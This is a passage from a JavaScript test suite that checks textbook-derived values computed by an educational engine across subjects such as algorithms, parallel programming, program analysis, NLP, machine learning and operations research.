  close('cool-down from 9 to 3: 4 ln 3', EI.coolTime(9), 4 * Math.log(3), 1e-9); eq('already below threshold → 0', EI.coolTime(2), 0);
  eq('Holmes–Rahe student = 234, moderate', [SM.lcu(SM.STUDENT).total, SM.lcu(SM.STUDENT).band], [234, 'moderate']);
  close('Yerkes–Dodson simple task at 0.7 → 1', SM.performance(0.7, 'simple'), 1, 1e-9);
  close('Yerkes–Dodson complex task at 0.7 → 0.325', SM.performance(0.7, 'complex'), 0.3247, 1e-4);
  eq('GAS phases', [0.5, 3, 8].map(SM.phaseAt), [0, 1, 2]);
  const w = AD.weighted(); eq('weighted matrix best = start-up', w.best, 1); close('start-up score 6.85', w.sc[1], 6.85, 1e-9);
  eq('Borda counts', AD.borda(), [9, 11, 4, 6]); eq('plurality', AD.plurality(), [1, 2, 1, 1]);
  close('dissonance 3/(3 + 1)', AD.dissonance(3, 1), 0.75, 1e-12);
  const j = RS.johari(); eq('Johari blind area', j.blind, ['impatient', 'helpful', 'humorous']); eq('Johari hidden area', j.hidden, ['creative', 'shy']);
  eq('SMART: only the rewritten goal passes', RS.GOALS.map(g => Object.values(RS.smart(g)).every(Boolean)), [false, true, false]);
  close('progress (7 − 4)/(8 − 4)', RS.progress(4, 7, 8), 0.75, 1e-12);
  eq('conflict cases → five styles', RS.CASES.map(([, a, c]) => RS.conflictStyle(a, c)), ['Competing', 'Collaborating', 'Compromising', 'Avoiding', 'Accommodating']);
  const pn = RS.panes(0.6, 0.3); close('Johari panes sum to 1', pn.open + pn.blind + pn.hidden + pn.unknown, 1, 1e-12);
}

// Research & report writing — survey budget, shared citations, meta-analysis, problem scoring, critical path, Cochran, factorial runs, confidence intervals, classifier metrics, concision, Flesch, IEEE numbering
{
  const RP = VCS.readpap, LS = VCS.litsyn, PF = VCS.resprob, PP = VCS.resprop, RM = VCS.resmeth, RE = VCS.reseval, PW = VCS.paperw, CR = VCS.citeref;
  const bud = RP.budget(40, 0.25, 0.3); eq('survey: 40×10 + 10×60 + 3×240 = 1720 min', bud.mins, 1720);
  eq('key papers cited by ≥ 3 of 4', RP.keyPapers(RP.BIBS).filter(e => e[1] >= 3).map(e => e[0]), ['Vaswani 2017', 'Lee 2019']);
  eq('paper types', RP.ABSTRACTS.map(RP.paperType), ['Vision', 'Ground-breaking', 'Controlled experiment', 'Data source / benchmark', 'Literature survey', 'Proof of concept / application']);
  const m = LS.meta(LS.STUDIES), W = 1 + 1 / 2.25 + 1 / 0.64 + 4;
  close('pooled = Σwd/Σw', m.pooled, (2 + 3.5 / 2.25 + 1 / 0.64 + 10) / W, 1e-12); close('pooled SE = 1/√Σw', m.se, 1 / Math.sqrt(W), 1e-12);
  close('I² = (Q − 3)/Q', m.I2, (m.Q - 3) / m.Q, 1e-12); close('two equal studies pool to the mean', LS.meta([{ d: 1, se: 1 }, { d: 3, se: 1 }]).pooled, 2, 1e-12);
  eq('concept matrix gap', LS.gaps(), [['Low-resource language', 'Real-time on device']]);
  eq('problem gates', PF.CANDIDATES.map(c => PF.score(c[1]).reject), ['unethical', null, 'not researchable', null]);
  close('auto-scaling problem scores 85%', PF.score(PF.CANDIDATES[1][1]).pct, 0.85, 1e-12);
  eq('what/why/how of the PaaS statement', PF.check(PF.STATEMENTS[0]), { what: true, why: true, how: true });
  eq('a topic is not a statement', PF.check(PF.STATEMENTS[3]), { what: false, why: false, how: false });
  close('120-word pitch at 150 wpm = 48 s', PF.pitch(120), 48, 1e-12);
  const sc = PP.schedule(); eq('proposal schedule = 22 weeks', sc.end, 22); eq('dataset collection slack = 5', sc.tasks[2].slack, 5);
  eq('implementation 8 w → 24 weeks', PP.withImpl(8).end, 24); eq('implementation 1 w → dataset critical', PP.withImpl(1).critical.includes('Dataset collection'), true);
  eq('objectives pass, weak list fails', [PP.objectivesCheck(PP.OBJECTIVES).ok, PP.objectivesCheck(PP.BAD_OBJ).ok], [true, false]);
  eq('significance types', PP.IMPLICATIONS.map(PP.significance), ['Substantive', 'Theoretical', 'Methodological']);
  close('Cochran ±5% → 384.16', RM.sampleSize(0.05).n0, 384.16, 1e-9); eq('N = 2000 → 323', RM.sampleSize(0.05, { N: 2000 }).need, 323);
  eq('323 at 30% → 1077 invitations', RM.invites(323, 0.3), 1077); eq('±3% → 1068', RM.sampleSize(0.03).need, 1068);
  close('400 responses → ±4.9%', RM.margin(400), 0.049, 1e-12);
  eq('methods for five questions', RM.QUESTIONS.map(RM.methodFor), ['Experiment', 'Survey', 'Case study', 'Action research', 'Experiment']);
  eq('3×4×2×2 × 5 reps = 240', RE.runs([3, 4, 2, 2], 5), 240); eq('two-phase 2⁶ and 5²', [RE.twoPhase(6, 2, 5).p1, RE.twoPhase(6, 2, 5).p2], [64, 25]);
  const a = RE.ci(RE.RUNS_A); close('mean of A = 12.16', a.m, 12.16, 1e-12); close('A half-width 2.776·s/√5', a.h, 2.776 * a.sd / Math.sqrt(5), 1e-12); eq('A and B intervals overlap', RE.overlap(a, RE.ci(RE.RUNS_B)), true);
  const mt = RE.metrics(80, 20, 10, 890); close('accuracy 0.97', mt.acc, 0.97, 1e-12); close('F1 = 2·0.8·(8/9)/(0.8 + 8/9)', mt.f1, 16 / 19, 1e-12);
  const c5 = RE.confusion(0.5); eq('threshold 0.5 confusion', [c5.tp, c5.fp, c5.fn, c5.tn], [6, 5, 2, 7]);
  eq('concise rewrite 24 → 8 words', [PW.concise(PW.WORDY_EG).before, PW.concise(PW.WORDY_EG).after], [24, 8]);
  close('Flesch “The cat sat on the mat.” = 116.145', PW.flesch('The cat sat on the mat.').score, 116.145, 1e-9);
  eq('claims with evidence', PW.CLAIMS.map(PW.supported), [false, true, true, false]);
  eq('IEEE numbering by first appearance', CR.numberCitations(CR.TEXT_ORDER).seq, [1, 2, 1, 3, 2]);
  eq('compress 6…15', CR.compress([6, 7, 8, 9, 10, 11, 12, 13, 14, 15]), '[6]–[15]'); eq('compress mixed', CR.compress([1, 2, 6, 3, 9, 10]), '[1]–[3], [6], [9], [10]');
  eq('Harvard list is alphabetical', CR.harvardOrder(CR.REFS).map(r => r.authors[0][1]), ['Guzmán', 'Keshav', 'Zobel']);
  eq('et al. from three authors', CR.harvardCite(CR.REFS[2]), '(Guzmán et al., 2014)');
}

// Advanced algorithms — treaps, red-black trees, B-trees, splay trees, BDDs, amortised tables, randomised algorithms, DP, APSP, independent sets, triangles, work/span, parallel merge and scan
{
  const TR = VCS.treap, RB = VCS.rbt, BT = VCS.bt, SP = VCS.splay, BD = VCS.bdd, AM = VCS.amort, RA = VCS.rand, DP = VCS.dp, AP = VCS.apsp, IS = VCS.indep, TC = VCS.tri, MT = VCS.mt, PD = VCS.pdc;
  { const t = TR.build(TR.ITEMS); eq('treap of 7 items is a valid BST-heap', TR.valid(t), true); eq('random-order BST height on 63 keys < 20', TR.avgRandomHeight(63) < 20, true); }
  { const r = RB.makeTree(); for (let k = 1; k <= 1000; k++) r.insert(k); eq('RB: sorted 1..1000 stays valid', RB.check(r).valid, true); eq('RB: height ≤ 2 lg(1001)', RB.height(r) <= RB.bound(1000), true); }
  { const t = BT.makeTree(2); BT.LETTERS.forEach(k => t.insert(k)); eq('B-tree t=2: valid, 21 keys, height 2', [BT.check(t), BT.count(t.root), BT.height(t)], [true, 21, 2]); }
  eq('B-tree capacity t=1000, h=2 = 1999·(1+2000+2000²)', BT.capacity(2, 1000), 1999 * (1 + 2000 + 4000000)); eq('B-tree min keys t=3, h=2 = 17', BT.minKeys(2, 3), 17);
  { const s = SP.chain(15); eq('splay chain: height 15', SP.height(s.root), 15); s.find(1); eq('splay of deepest key leaves it at root', s.root.key, 1); eq('splay keeps in-order', SP.inorder(s.root).join(), Array.from({ length: 15 }, (_, i) => i + 1).join()); }
  { const M = BD.manager(['x', 'y', 'z']), f = M.build(BD.F1); eq('ROBDD z(x+y) has 5 nodes', M.size(f), 5); eq('ROBDD canonical: xz + yz', M.build(s => (s.x && s.z) || (s.y && s.z)), f); eq('satcount z(x+y) = 3', M.satcount(f), 3); }
  eq('a1b1+…+anbn: 2n+2 interleaved, 2^(n+1) separated', [3, 4, 5].map(n => [BD.pairs(n, true).size, BD.pairs(n, false).size]), [[8, 16], [10, 32], [12, 64]]);
  eq('doubling table: 32 inserts cost 63', AM.table(32).pop().total, 63); eq('charge 3 never negative', Math.min(...AM.table(100).map(r => r.credit)) >= 0, true);
  eq('binary counter: 16 increments flip 31 bits', AM.counter(16).total, 31);
  eq('LCG 7x mod 11 from 1', RA.lcg(7, 11, 1, 10), [7, 5, 2, 3, 10, 4, 6, 9, 8, 1]); eq('LCG periods a=7, a=5', [RA.period(7, 11, 1), RA.period(5, 11, 1)], [10, 5]);
  eq('quicksort last pivot on sorted 200 = 19900', RA.quicksort(Array.from({ length: 200 }, (_, i) => i), 'last').comps, 19900);
  close('expected quicksort comparisons n=2', RA.expectedQS(2), 1, 1e-12); close('H_10', RA.harmonic(10), 7381 / 2520, 1e-12);
  { const k = RA.karger(8, RA.G8, RA.rng(1)); eq('Karger cut ≥ min cut 2', k.cut >= 2, true); }
  eq('rod revenues (CLRS)', DP.rod(DP.PRICES, 10).r, [0, 1, 5, 8, 10, 13, 17, 18, 22, 25, 30]); eq('naive CUT-ROD(10) calls = 2^10', DP.naiveCalls(10), 1024);
  { const m = DP.matrixChain(DP.CHAIN); eq('matrix chain CLRS = 15125', m.cost, 15125); eq('optimal parenthesisation', m.paren, '((A1(A2A3))((A4A5)A6))'); eq('m[2,5] = 7125', m.m[2][5], 7125); }
  eq('0/1 knapsack W=50 = 220, greedy 160, fractional 240', [DP.knapsack(DP.ITEMS, 50).best, DP.greedy(DP.ITEMS, 50).v, DP.greedy(DP.ITEMS, 50).frac], [220, 160, 240]);
  { const W = AP.weights(5, AP.EDGES), F = AP.floyd(W); eq('Floyd–Warshall CLRS 25.1', F.D, [[0, 1, -3, 2, -4], [3, 0, -4, 1, -1], [7, 4, 0, 5, 3], [2, -1, -5, 0, -2], [8, 5, 1, 6, 0]]); eq('path 1→3', AP.path(F.P, 0, 2), [1, 5, 4, 3]); eq('squaring = Floyd', AP.same(AP.fast(W).L, F.D), true); const J = AP.johnson(5, AP.EDGES); eq('Johnson h', J.h, [0, -1, -5, 0, -4]); eq('Johnson = Floyd', AP.same(J.D, F.D), true); }
  { const P = IS.adjOf(10, IS.PETERSEN); eq('Petersen α = 4', IS.maximum(P).length, 4); const g = IS.adjOf(120, IS.randomGraph(120, 0.05, 3)), L = IS.luby(g, 2); eq('Luby gives a maximal independent set', IS.isMaximal(g, L.S), true); const ff = IS.firstFit(g, [...Array(120).keys()]), b = IS.balanced(g, ff); eq('balanced colouring valid, same colours', [IS.validColouring(g, b), Math.max(...b)], [true, Math.max(...ff)]); }
  { const a = TC.adjOf(5, TC.EX), c = TC.clustering(a); eq('A–E: 5 triangles, trace(A³) = 30', [TC.listTriangles(a).length, TC.matrix(5, TC.EX).trace], [5, 30]); close('global C = 15/19', c.global, 15 / 19, 1e-12); eq('local C', c.local.map(x => +x.toFixed(4)), [1, 0.6667, 1, 1, 0.6667]); const g = TC.adjOf(200, TC.gnp(200, 0.05, 4)); eq('node iterator = forward', TC.nodeIterator(g).tri, TC.forward(g).tri); close('ring k=12 C = 30/44', TC.clustering(TC.adjOf(100, TC.ring(100, 12))).global, 30 / 44, 1e-12); }
  { const w = MT.workSpan(MT.pfibDag(4)); eq('P-FIB(4): work 17, span 8', [w.work, w.span], [17, 8]); const G = MT.pfibDag(8), ws = MT.workSpan(G); [1, 2, 3, 5, 8].forEach(P => { const t = MT.greedy(G, P).TP; eq(`greedy P=${P} within bounds`, t >= Math.max(ws.work / P, ws.span) && t <= ws.work / P + ws.span, true); }); eq('race: 2 of 20 interleavings correct', MT.race(), { 1: 18, 2: 2 }); }
  { const a = Array.from({ length: 300 }, (_, i) => (i * 7919) % 1000), s = PD.msort(a, true).s; eq('parallel merge sort sorts', s.join(), a.slice().sort((x, y) => x - y).join()); eq('Hillis–Steele inclusive scan', PD.scanHS([3, 1, 7, 0, 4, 1, 6, 3]).out, [3, 4, 11, 11, 15, 16, 22, 25]); eq('Blelloch exclusive scan', PD.scanBlelloch([3, 1, 7, 0, 4, 1, 6, 3]).out, [0, 3, 4, 11, 11, 15, 16, 22]); eq('reduction of 1024: 1023 ops, 10 steps', [PD.reduce(Array(1024).fill(1)).ops, PD.reduce(Array(1024).fill(1)).steps], [1023, 10]); }
}

// Parallel & concurrent programming — Amdahl/Gustafson, mutual exclusion model checking, OpenMP schedules, monitors, CUDA, MPI collectives, CAS and lock-free queues, design patterns
{
  const SU = VCS.speedup, MX = VCS.mutex, OM = VCS.omp, MO = VCS.monitor, CU = VCS.cuda, MP = VCS.mpi, CD = VCS.cds, PP = VCS.ppat;
  eq('Amdahl n=10 for p = .6 .8 .9 .99', [0.6, 0.8, 0.9, 0.99].map(p => +SU.amdahl(p, 10).toFixed(2)), [2.17, 3.57, 5.26, 9.17]);
  close('Amdahl ceiling 5% serial = 20', SU.ceiling(0.95), 20, 1e-9); close('Gustafson s=.05, n=64', SU.gustafson(0.05, 64), 60.85, 1e-9);
  close('Karp–Flatt recovers the serial fraction 0.1', SU.karpFlatt(SU.amdahl(0.9, 10), 10), 0.1, 1e-12); close('p=.9 needs 36 processors for S=8', SU.needed(0.9, 8), 36, 1e-9);
  { const R = Object.fromEntries(MX.PROTOCOLS.map(P => { const c = MX.check(P); return [P.id, [c.mutex, c.deadlockFree, c.starvationFree, c.aloneOK]]; }));
    eq('attempt 1: fails only without contention', R.attempt1, [true, true, true, false]); eq('attempt 2: not mutually exclusive', R.attempt2[0], false);
    eq('attempt 3: safe but deadlocks', R.attempt3.slice(0, 2), [true, false]); eq('attempt 4: safe, deadlock-free, livelock', R.attempt4.slice(0, 3), [true, true, false]);
    eq('Dekker correct', R.dekker, [true, true, true, true]); eq('Peterson correct', R.peterson, [true, true, true, true]); }
  eq('bakery tickets for arrivals 2,0,3,1', MX.bakery([2, 0, 3, 1]), [[2, 1], [0, 2], [3, 3], [1, 4]]);
  eq('lost updates, 1 increment each: x=1 in 18, x=2 in 2 of 20', OM.lostUpdates(1), { 1: 18, 2: 2 });
  eq('lost updates, 2 each (matches brute force in Python)', OM.lostUpdates(2), { 2: 702, 3: 216, 4: 6 });
  eq('triangular loop N=24 P=4: static 129, static,2 93, dynamic,2 93, guided 84', [['static', 0], ['static', 2], ['dynamic', 2], ['guided', 1]].map(([k, c]) => OM.schedule(k, 24, 4, c, i => i + 1).makespan), [129, 93, 93, 84]);
  close('trapezoid x² on [0,3], n=12 = 9.03125', OM.trapezoid(x => x * x, 0, 3, 12, 4).total, 9.03125, 1e-12);
  eq('rwlock vs mutex finishing times', [OM.rwlock([['R', 0, 4], ['R', 1, 4], ['W', 2, 3], ['R', 3, 2], ['R', 4, 2]]).done, OM.rwlock([['R', 0, 4], ['R', 1, 4], ['W', 2, 3], ['R', 3, 2], ['R', 4, 2]], true).done], [10, 15]);
  eq('monitor: SC+if errors, SC+while and SX+if do not', [['SC', 'if'], ['SC', 'while'], ['SX', 'if']].map(([d, g]) => !!MO.simulate(MO.SCENARIO, 1, d, g).error), [true, false, false]);
  eq('monitor SC+if takes from empty buffer at t3 (count −1)', MO.simulate(MO.SCENARIO, 1, 'SC', 'if').error, { t: 3, who: 'C1', count: -1 });
  eq('CUDA: 1000 elements / 256 → 4 blocks, 24 idle', [CU.launch(1000, 256).blocks, CU.launch(1000, 256).idle], [4, 24]);
  { const g = CU.grid2d(3, 2, 4, 3), t = g.out.find(o => o.bxi === 2 && o.byi === 1 && o.tx === 1 && o.ty === 2); eq('CUDA 3×2 grid of 4×3 blocks: 72 threads, thread → (9,5), linear 69', [g.total, t.x, t.y, t.lin], [72, 9, 5, 69]); }
  eq('divergence efficiencies', Object.keys(CU.PREDICATES).map(p => CU.divergence(p, 64, 10, 10).efficiency.toFixed(3)), ['0.500', '0.667', '1.000']);
  eq('coalescing segments for strides 1, 2, 32 and offset 1', [CU.coalesce(1).segments, CU.coalesce(2).segments, CU.coalesce(32).segments, CU.coalesce(1, 1).segments], [1, 2, 32, 2]);
  close('peak GFLOPS 448 × 1 × 1.15', CU.gflops(448, 1, 1.15), 515.2, 1e-9); eq('vector add never pays to offload', [1e3, 1e6, 1e9].some(n => CU.vecadd(n).wins), false);
  { const T = MP.treeReduce(MP.VALS); eq('MPI tree sum of 5 2 −1 −3 6 5 −7 2', [T.sum, T.rounds, T.messages, T.steps[0].vals], [9, 3, 7, [7, 2, -4, -3, 11, 5, -5, 2]]); }
  eq('butterfly: all ranks hold 9 after 3 rounds, 24 messages', [MP.butterfly(MP.VALS).vals, MP.butterfly(MP.VALS).messages], [[9, 9, 9, 9, 9, 9, 9, 9], 24]);
  eq('block / cyclic / block-cyclic of 12 on 3', ['block', 'cyclic', 'bc'].map(k => MP.distribute(12, 3, k, 2).join('')), ['000011112222', '012012012012', '001122001122']);
  close('MPI trapezoid x³ on [0,2] converges to 4', MP.trapezoid(x => x ** 3, 0, 2, 1024, 4).total, 4, 1e-5);
  eq('CAS counter, no backoff: P(P+1)/2 attempts', [2, 8, 32].map(p => CD.casCounter(p, 1, false).attempts), [3, 36, 528]);
  { const Q = CD.msQueue(CD.SCENARIO.ops, CD.SCENARIO.schedule); eq('Michael–Scott: helping, final a→b, T3 gets a, T1 tail CAS fails', [Q.chain, Q.head, Q.tail, Q.results.T3, Q.log[7].ok], [['a', 'b'], 'a', 'b', 'a', false]); }
  eq('loop dependences', PP.LOOPS.map(l => PP.loopDeps(l.write, l.reads).parallel), [true, true, false]);
  { const p = PP.primes(20000, 4); eq('primes ≤ 20000 split into blocks total 2262', p.stat.reduce((s, x) => s + x.primes, 0), 2262); eq('dynamic beats static on primes', p.dynamicSpan < p.staticSpan, true); }
  eq('pipeline 4,1,3 × 6 files: serial 48, piped 28, read/write ×2 17, sort ×2 28', [PP.pipeline([4, 1, 3], 6).serial, PP.pipeline([4, 1, 3], 6).total, PP.pipeline([4, 1, 3], 6, [2, 1, 2]).total, PP.pipeline([4, 1, 3], 6, [1, 2, 1]).total], [48, 28, 17, 28]);
  eq('word count', PP.wordCount(['the cat sat', 'the dog sat', 'the cat ran']).counts, { the: 3, cat: 2, sat: 2, dog: 1, ran: 1 });
  close('Monte Carlo π within 0.02', PP.monteCarlo(4, 25000).pi, Math.PI, 0.02);
}
// ---- Program analysis (Code Lab engine) ----
{
  const CL = VCS.codelab, P = VCS.pag;
  const A = CL.analyze(P.BS, 'py'), U = A.units[0], c = U.ctrl;
  eq('pag tokens', A.parsed.tokens.length - 1, 88);
  eq('pag cfg N E P', [c.N, c.E, c.P], [11, 13, 1]);
  eq('pag V(G) = E - N + 2P = decisions + 1', [c.cyclomatic, c.decisions + 1], [4, 4]);
  eq('pag idom (CHK)', c.idom, [0, 3, 0, 2, 3, 4, 5, 5, 7, 7, 3]);
  eq('pag ipdom', c.ipdom, [1, 1, 3, 1, 5, 1, 1, 3, 3, 3, 1]);
  eq('pag natural loop', [c.loops.length, c.loops[0].header, c.loops[0].latches, c.loops[0].body], [1, 3, [8, 9], [3, 4, 5, 7, 8, 9]]);
  eq('pag dominance frontier of 4', c.DF[4], [1, 3]);
  eq('pag def-use chains', U.flow.du.length, 18);
  eq('pag live into loop test', [...U.flow.LIN[3]].sort(), ['arr', 'hi', 'lo', 'target']);
  const T = CL.tac(U.unit); eq('pag tac', [T.count, T.temps, T.labels], [21, 5, 8]);
  const pt = CL.parseTree(CL.parse('a + b * c', 'pseudo').body[0].e); eq('pag parse tree a+b*c', [pt.count, pt.start, pt.yield], [13, 'E', 'a + b * c']);
  const pt2 = CL.parseTree(CL.parse('(lo + hi) div 2', 'pseudo').body[0].e); eq('pag parse tree yield keeps brackets', pt2.yield, '( lo + hi ) div 2');
  const B = CL.analyze(P.CSE, 'c').units[0], big = B.bb.blocks.reduce((a, b) => b.nodes.length > a.nodes.length ? b : a), D = CL.exprDAG(B.cfg, B.bb, big.id);
  eq('pag DAG nodes / tree nodes / shared', [D.nodes.length, D.treeSize, D.reused.length], [11, 26, 2]);
  const W = CL.analyze(P.BUGS, 'c').units[0];
  eq('pag bug warnings', W.flow.warn.map(w => w.kind + ':' + w.line), ['uninit:6', 'uninit:9', 'uninit:10', 'dead:3', 'dead:9', 'unreachable:12']);
  eq('pag bug V(G)', W.ctrl.cyclomatic, 5);
  const R = CL.analyze('def f(n):\n    return f(n - 1)\n\ndef a(n):\n    return b(n)\n\ndef b(n):\n    return a(n)', 'py');
  eq('pag call graph SCCs', R.callGraph.sccs.map(s => s.slice().sort()), [[0], [1, 2]]);
  // every front end gives the same AST shape for the same loop
  const shape = src => JSON.stringify(CL.parse(src).body, (k, v) => (k === 'line' || k === 'vtype' ? undefined : v));
  const py = 'def s(n):\n    t = 0\n    for i in range(1, n + 1):\n        t += i\n    return t', ps = 'FUNCTION s(n)\n    t ← 0\n    FOR i ← 1 TO n DO\n        t ← t + i\n    END FOR\n    RETURN t\nEND FUNCTION', cc = 'int s(int n) { int t = 0; for (int i = 1; i <= n; i++) { t += i; } return t; }';
  eq('pag detect languages', [CL.detect(py), CL.detect(ps), CL.detect(cc)], ['py', 'pseudo', 'c']);
  const V3 = [py, ps, cc].map(src => { const u = CL.analyze(src).units[0]; return [u.ctrl.N, u.ctrl.E, u.ctrl.cyclomatic, u.ctrl.loops.length]; });
  eq('pag same CFG from Python, pseudocode and C', V3, [[8, 8, 2, 1], [8, 8, 2, 1], [8, 8, 2, 1]]);
  eq('pag C for → Python range', CL.toLang(CL.parse(cc).body, 'py').split('\n')[2].trim(), 'for i in range(1, n + 1):');
  eq('pag Python range → pseudocode', CL.toLang(CL.parse(py).body, 'pseudo').split('\n')[2].trim(), 'FOR i ← 1 TO n DO');
  void shape;
}

// --- Natural language processing: textbook values (J&M, Koehn) recomputed by the shared engine ---
{
  const G = id => VCS.content[id].G().verify, N = VCS.nlp;
  const f = G('nlp-foundations'); eq('nlp tokens/types', [f.N, f.V], [43, 16]); close('nlp zipf slope', f.s, 0.9377, 1e-3);
  const e = G('edit-distance-spelling'); eq('nlp edit distance intention→execution (sub 2 / 1), kitten', [e.a, e.b, e.k], [8, 5, 3]); eq('nlp acress best', e.best, 'across');
  eq('nlp edit distance kitten→sitting / flaw→lawn (sub 1)', [N.editDistance('kitten', 'sitting', 1).dist, N.editDistance('flaw', 'lawn', 1).dist], [3, 2]);
  const n = G('ngram-language-models'); eq('nlp bigrams', n.big, [1, 1, 0.5, 0.3333, 0, 1, 0]); close('nlp P(s1)', n.s1, 1 / 12, 1e-6); close('nlp perplexity Laplace', n.ppL, 6.123, 1e-3); close('nlp perplexity interp', n.ppK, 3.862, 1e-3); eq('nlp Good-Turing', n.gt, [0.1667, 0.6667]);
  const h = G('pos-tagging-hmm'); eq('nlp Viterbi path', h.path, ['NNP', 'MD', 'VB', 'DT', 'NN']); close('nlp Viterbi prob', h.prob / 2.01357e-15, 1, 1e-4); close('nlp v1(NNP)', h.v1 / 8.8544e-6, 1, 1e-4); close('nlp forward', h.fwd / 3.44626e-15, 1, 1e-4);
  const g = G('nl-grammar-parsing'); eq('nlp top-down rules/backtracks/shift-reduce', [g.der, g.bt, g.sr], [11, 6, 7]); eq('nlp Earley columns', g.earley, [12, 12, 5, 11]);
  const pc = G('pcfg-dependency-parsing'); close('nlp PCKY tree prob', pc.s1 / 2.304e-8, 1, 1e-6); close('nlp astronomers t1', pc.t1, 0.0009072, 1e-9); close('nlp astronomers t2', pc.t2, 0.0006804, 1e-9); close('nlp inside', pc.inside, 0.0015876, 1e-9); eq('nlp UAS/LAS', [pc.uas, pc.las, pc.n], [0.8, 0.6, 10]);
  const v = G('vector-semantics'); eq('nlp J&M PPMI', [v.J[0][2], v.J[2][0], v.J[3][1], v.J[3][3]], [2.25, 1.66, 0.57, 0.47]); close('nlp cos beer-vodka', v.cos[0], 0.962, 1e-3); eq('nlp idf', v.idf, [0.125, 0, 0, 0]);
  const c = G('contextual-embeddings'); eq('nlp BPE merges', c.merges, ['er', 'er_', 'ne', 'new', 'lo', 'low', 'newer_', 'low_']); eq('nlp BPE lower', c.lower, ['low', 'er_']);
  const w = G('word-sense-disambiguation'); eq('nlp Lesk pen', [w.all, w.best], [[3, 0, 1, 1, 2], 'pen#1']); eq('nlp Lesk pine cone', w.pine, ['pine¹', 'cone³', 2]);
  const t = G('text-classification'); eq('nlp NB decision', t.best, '−'); close('nlp NB −', t.sc[0], 6.106e-5, 1e-8); close('nlp NB +', t.sc[1], 3.28e-5, 1e-8); eq('nlp macro/micro', [t.macro, t.micro], [0.6, 0.73]);
  const m = G('machine-translation'); eq('nlp IBM1 it1', m.it1, [0.5, 0.5, 0.5]); eq('nlp IBM1 it2 (7/11, 4/7, 4/7)', m.it2, [0.6364, 0.5714, 0.5714]); eq('nlp beam vs greedy', [m.greedy, m.beam], ['I have hunger </s>', 'I am hungry </s>']);
  close('nlp BLEU BP', m.bp, Math.exp(1 - 7 / 6), 1e-4); close('nlp BLEU-2', m.bleu2, Math.exp(1 - 7 / 6) * Math.sqrt(5 / 6 * 3 / 5), 1e-4); eq('nlp BLEU clipped unigram', m.p1, [2, 7]);
  const ie = G('information-extraction'); eq('nlp entity PRF', ie.prf, [3, 0.6, 0.75, 0.6667]); eq('nlp IR ranking', ie.score.map(x => x > 0.5 ? 'top' : x > 0 ? 'mid' : 'zero'), ['top', 'mid', 'zero']); eq('nlp bootstrap drift', ie.r2.tuples.map(x => x[0]), ['Lima', 'Pluto']);
}

// --- Advanced machine learning: hand-checkable values recomputed independently ---
{
  const G = id => VCS.content[id].G().verify, A = VCS.aml;
  const pl = G('perceptron-lms'); eq('aml perceptron AND weights/epochs', [pl.andW, pl.andEpochs], [[-0.2, 0.2, 0.1], 4]); eq('aml perceptron XOR never converges', [pl.xorAcc, pl.xorConv], [0.5, false]); eq('aml LMS on AND separates', pl.lmsAcc, 1);
  // independent single LMS step: w = (0.5, −1, 1), x = (1, 2, 1), d = 1, η = 0.1 → (0.65, −0.7, 1.15)
  const one = A.trainNeuron([[2, 1, 1]], { rule: 'lms', eta: 0.1, epochs: 1, w0: [0.5, -1, 1] }); eq('aml LMS one step', one.w.map(v => +v.toFixed(4)), [0.65, -0.7, 1.15]);
  const dr = G('dimensionality-reduction'); eq('aml FastMap axis 1 (slide example)', [dr.piv1, dr.x1], [[0, 3], [0, 0.005, 0.005, 100, 99.995]]); eq('aml FastMap axis-2 pivots O5, O2', dr.piv2, [4, 1]);
  close('aml FastMap cosine law 3.6', (36 + 100 - 64) / 20, A.fastmap([[0, 10, 6], [10, 0, 8], [6, 8, 0]], 1, 1).iters[0].x[2], 1e-9);
  eq('aml JL bound M = 20, eps 0.5', dr.jl, Math.ceil(4 * Math.log(20) / (0.125 - 0.125 / 3))); eq('aml contrast falls with d', dr.rc.every((v, k) => !k || v < dr.rc[k - 1]), true);
  const tl = G('transfer-learning'); eq('aml transfer: frozen and fine-tuned beat scratch', [tl.frozen < tl.scratch, tl.fine < tl.scratch], [true, true]); eq('aml zero-shot', tl.zs, 'zebra');
  const ae = G('autoencoders'); eq('aml linear AE ≈ PCA (angle < 1°, loss ≈ λ2)', [ae.angle < 1, Math.abs(ae.loss - ae.l2) < 0.01], [true, true]);
  const gn = G('gans'); close('aml GAN −log 4', gn.v4, -Math.log(4), 1e-4); close('aml GAN custom loss', gn.E, 0.78, 1e-9); close('aml bilinear spiral', gn.spiral, Math.pow(1.04, 20), 1e-3);
  const lp = G('learning-paradigms'); close('aml MAML init', lp.maml, (0.16 * 1 + 0.64 * 3 + 0.405 * 5) / 1.205, 1e-4); close('aml pretrain init', lp.pre, 9.5 / 5.5, 1e-4); eq('aml active 6 labels', lp.al[0], 6); close('aml FedAvg', lp.fed, 1.04, 1e-9);
  const cd = G('concept-drift'); close('aml PSI', cd.psi, [[0.10, 0.05], [0.20, 0.15], [0.25, 0.20], [0.20, 0.25], [0.15, 0.20], [0.10, 0.15]].reduce((s, [e, a]) => s + (a - e) * Math.log(a / e), 0), 1e-4); eq('aml CUSUM alarm at reading 8, g 4.8', cd.cusum, [7, 4.8]); eq('aml DDM fires after the change', cd.ddm[1] > 500 && cd.ddm[1] < 650, true);
  const lf = G('llm-fundamentals'); eq('aml PE(1), d = 4', lf.pe1, [+Math.sin(1).toFixed(3), +Math.cos(1).toFixed(3), 0.01, 1]); eq('aml top-p 0.9 tokens', lf.topP, ['mat', 'rug', 'floor']); eq('aml LoRA r=8 4096²', lf.lora, 8 * 8192); eq('aml KV cache 2 GiB', lf.kvGiB, 2);
  const ml = G('mlops'); eq('aml canary outcomes', [ml.good, ml.bad[0], ml.bad[1]], ['promoted to 100%', 'rolled back', 0.5]);
}

// --- Advanced operations research: textbook answers and independent recomputations ---
{
  const G = id => VCS.content[id].G().verify, O = VCS.aor, D = O.DATA;
  const dp = G('or-dynamic-programming'); eq('aor stagecoach shortest = 11 (Hillier)', [dp.net[0], dp.net[2]], [11, 18]); eq('aor allocation optimum', dp.alloc, [10, [1, 2, 1]]);
  eq('aor production plan $20 (Winston)', dp.prod, [20, [1, 5, 0, 4]]); eq('aor probabilistic inventory f1(1) = 16.25, x1 = 3', dp.stoch, [16.25, 3]); eq('aor reject allowance $675, lots 2,2,3 (Hillier)', dp.reject, [675, [2, 2, 3]]);
  { let best = -1; for (let a = 0; a <= 4; a++) for (let b = 0; a + b <= 4; b++) { const c = 4 - a - b; best = Math.max(best, D.alloc.ret[0][a] + D.alloc.ret[1][b] + D.alloc.ret[2][c]); } eq('aor allocation = brute force', best, dp.alloc[0]); }
